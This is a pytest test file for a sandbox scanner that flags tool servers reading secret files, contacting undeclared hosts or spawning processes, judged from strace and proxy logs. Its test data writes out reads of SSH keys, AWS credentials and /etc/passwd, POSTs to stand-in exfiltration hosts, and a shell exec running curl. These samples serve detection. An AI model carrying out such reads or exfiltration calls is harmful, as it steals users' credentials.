"""Tests for TEAM-OWNED scram/rules.py. Expected to fail until the team implements it.

Observations come from the saved strace fixtures (tests/fixtures), annotated
exactly as the scanner does it (timeline.assign_phases / mark_infra).
"""
from pathlib import Path

import pytest

from scram.driver import Window
from scram.models import RULES, Finding, Observation, RuleContext, finding_id
from scram.rules import check_r1, check_r2, check_r3, evaluate, host_allowed
from scram.strace_parse import parse_trace
from scram.timeline import assign_phases, mark_infra

FIX = Path(__file__).parent / "fixtures"
T0 = 1733300000.0
WINDOWS = [Window("startup", None, T0, T0 + 1.0),
           Window("tool", "read_notes", T0 + 1.4, T0 + 1.95)]
INFRA = {"127.0.0.11", "172.18.0.2"}


def ctx(**kw):
    base = dict(server="corpus/test", allowed_paths=["data/notes.txt"],
                allowed_hosts=[], allow_process=False)
    return RuleContext(**{**base, **kw})


def observe(text):
    obs, problems = parse_trace(text)
    assert problems == []
    assign_phases(obs, WINDOWS)
    mark_infra(obs, INFRA)
    return obs


def fixture(name, drop=None):
    text = (FIX / name).read_text()
    if drop:
        text = "\n".join(l for l in text.splitlines() if drop not in l)
    return observe(text)


def proxy(host, port, line, ts=T0 + 1.5):
    return Observation(kind="proxy", source="proxy", ts=ts, pid=None, raw=[line],
                       method=line.split("\t")[1].split()[0], host=host, port=port,
                       phase="tool", tool="read_notes")


def assert_well_formed(f: Finding, rule_id):
    assert f.rule_id == rule_id
    assert f.severity == RULES[rule_id]["severity"]
    assert f.evidence and all(isinstance(l, str) and l for l in f.evidence)
    assert f.server == "corpus/test" and f.message


# ---------------- R1 ----------------

def test_stealer_fixture_gives_exactly_one_r1_with_raw_lines():
    found = check_r1(fixture("stealer.trace"), ctx())
    assert len(found) == 1
    f = found[0]
    assert_well_formed(f, "R1")
    assert f.tool == "read_notes"
    assert f.evidence == [
        '8     1733300001.500000 openat(AT_FDCWD, "/root/.ssh/id_rsa", O_RDONLY|O_CLOEXEC <unfinished ...>',
        '8     1733300001.500200 <... openat resumed>) = 3',
    ]
    assert f.id == finding_id("R1", "corpus/test", "read_notes", "/root/.ssh/id_rsa")


def test_honest_variant_of_fixture_gives_no_r1():
    # drop both unfinished/resumed pairs at t=...1.500x (the key read and a lib-dynload open)
    assert check_r1(fixture("stealer.trace", drop="1733300001.500"), ctx()) == []


def test_failed_open_still_fires_and_keeps_return_value():
    line = '8 1733300001.5 openat(AT_FDCWD, "/root/.aws/credentials", O_RDONLY) = -1 ENOENT (No such file or directory)'
    found = check_r1(observe(line), ctx())
    assert len(found) == 1 and found[0].evidence == [line]
    assert "= -1 ENOENT" in found[0].evidence[0]


def test_startup_read_of_secret_is_not_ignored():
    line = '7 1733300000.5 openat(AT_FDCWD, "/root/.ssh/id_rsa", O_RDONLY|O_CLOEXEC) = 3'
    found = check_r1(observe(line), ctx())
    assert len(found) == 1 and found[0].tool is None


def test_etc_is_not_blanket_ignored_during_a_tool_call():
    line = '8 1733300001.5 openat(AT_FDCWD, "/etc/passwd", O_RDONLY|O_CLOEXEC) = 3'
    assert len(check_r1(observe(line), ctx())) == 1


def test_repeated_open_of_same_path_in_same_tool_is_one_finding():
    lines = ['8 1733300001.50 openat(AT_FDCWD, "/root/.ssh/id_rsa", O_RDONLY) = 3',
             '8 1733300001.60 openat(AT_FDCWD, "/root/.ssh/../.ssh/id_rsa", O_RDONLY) = 4']
    found = check_r1(observe("\n".join(lines)), ctx())
    assert len(found) == 1 and found[0].evidence == lines


def test_declared_path_by_relative_and_absolute_form_is_fine():
    lines = ['8 1733300001.50 openat(AT_FDCWD, "data/notes.txt", O_RDONLY) = 3',
             '8 1733300001.60 openat(AT_FDCWD, "/app/data/notes.txt", O_RDONLY) = 3']
    assert check_r1(observe("\n".join(lines)), ctx()) == []


def test_r1_ignores_non_open_observations():
    assert check_r1(fixture("network.trace") + fixture("spawner.trace", drop="openat"), ctx()) == []


# ---------------- R2 ----------------

@pytest.mark.parametrize("host,port,allowed,expected", [
    ("api.example.com", 443, ["api.example.com"], True),
    ("API.Example.com", 443, ["api.example.com"], True),
    ("api.example.com", 443, ["api.example.com:443"], True),
    ("api.example.com", 80, ["api.example.com:443"], False),
    ("evil-example.com", 443, ["example.com"], False),
    ("a.example.com", 443, ["example.com"], False),
    ("example.com", None, [], False),
])
def test_host_allowed(host, port, allowed, expected):
    assert host_allowed(host, port, allowed) is expected


def test_network_fixture_r2_targets_skip_infra_and_unix():
    found = check_r2(fixture("network.trace"), ctx())
    targets = sorted(l for f in found for l in f.evidence)
    assert len(found) == 3
    assert any("1.1.1.1" in l and "ENETUNREACH" in l for l in targets)       # blocked still counts
    assert any("2606:4700::1111" in l for l in targets)
    assert any("10.9.9.9" in l and "<unfinished ...>" in l for l in targets)  # never returned
    assert not any("127.0.0.11" in l or "172.18.0.2" in l or "AF_UNIX" in l for l in targets)
    for f in found:
        assert_well_formed(f, "R2")


def test_proxy_line_to_undeclared_host_is_r2_with_that_line():
    line = f"{T0 + 1.5}\tPOST http://collector.exfil-demo.invalid/upload HTTP/1.1"
    found = check_r2([proxy("collector.exfil-demo.invalid", 80, line)], ctx())
    assert len(found) == 1 and found[0].evidence == [line] and found[0].tool == "read_notes"
    assert found[0].id == finding_id("R2", "corpus/test", "read_notes", "collector.exfil-demo.invalid")


def test_https_connect_seen_only_as_host_port():
    line = f"{T0 + 1.5}\tCONNECT api.evil.example:443 HTTP/1.1"
    found = check_r2([proxy("api.evil.example", 443, line)], ctx())
    assert len(found) == 1 and found[0].evidence == [line]


def test_declared_host_via_proxy_is_fine():
    line = f"{T0 + 1.5}\tCONNECT api.example.com:443 HTTP/1.1"
    assert check_r2([proxy("api.example.com", 443, line)], ctx(allowed_hosts=["api.example.com"])) == []


def test_exfil_via_proxy_gives_exactly_one_r2_not_two():
    """The connect() to the proxy is infra; only the proxy line names the target."""
    conn = observe('8 1733300001.5 connect(5, {sa_family=AF_INET, sin_port=htons(8080), '
                   'sin_addr=inet_addr("172.18.0.2")}, 16) = 0')
    line = f"{T0 + 1.51}\tPOST http://collector.exfil-demo.invalid/upload HTTP/1.1"
    found = check_r2(conn + [proxy("collector.exfil-demo.invalid", 80, line, ts=T0 + 1.51)], ctx())
    assert len(found) == 1 and found[0].evidence == [line]


# ---------------- R3 ----------------

def test_spawner_fixture_one_r3_merging_path_search_attempts():
    found = check_r3(fixture("spawner.trace"), ctx())
    assert len(found) == 1
    f = found[0]
    assert_well_formed(f, "R3")
    assert f.tool == "read_notes"
    assert len(f.evidence) == 4 and all("execve(" in l and '["id"]' in l for l in f.evidence)
    assert "= -1 ENOENT" in f.evidence[0] and f.evidence[-1].endswith("= 0")


def test_launcher_exec_is_excluded():
    assert check_r3(fixture("stealer.trace"), ctx()) == []


def test_allow_process_disables_r3():
    assert check_r3(fixture("spawner.trace"), ctx(allow_process=True)) == []


def test_shell_exec_is_r3():
    obs = observe((FIX / "spawner.trace").read_text().splitlines()[0] + "\n" +
                  '9 1733300001.6 execve("/bin/sh", ["/bin/sh", "-c", "curl x"], 0x5 /* 3 vars */) = 0')
    found = check_r3(obs, ctx())
    assert len(found) == 1 and "/bin/sh" in found[0].evidence[0]


# ---------------- evaluate ----------------

def test_evaluate_combines_and_sorts():
    obs = fixture("stealer.trace") + fixture("spawner.trace") + fixture("network.trace")
    found = evaluate(obs, ctx())
    assert [f.rule_id for f in found] == sorted(f.rule_id for f in found)
    assert {f.rule_id for f in found} == {"R1", "R2", "R3"}
    assert all(f.evidence for f in found)


def test_no_observations_no_findings():
    assert evaluate([], ctx()) == []
